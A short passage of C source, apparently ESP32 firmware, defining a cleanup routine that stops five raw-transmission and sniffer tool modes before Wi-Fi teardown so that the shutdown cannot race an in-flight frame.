    tools_stop(2);
    tools_stop(3);
}

// Stop every raw-transmission tool and wait for the worker to quiesce.
// Called before Wi-Fi teardown (stop/de-init) so esp_wifi_stop() can never
// race an in-flight raw frame or an enabled sniffer mode.
void wifi_tools_stop_all(void)
{
    // Each tools_stop() waits for the worker to quiesce if that mode was
    // the active one, so try all five.
    tools_stop(1);
    tools_stop(2);
    tools_stop(3);
    tools_stop(4);
    tools_stop(5);
}
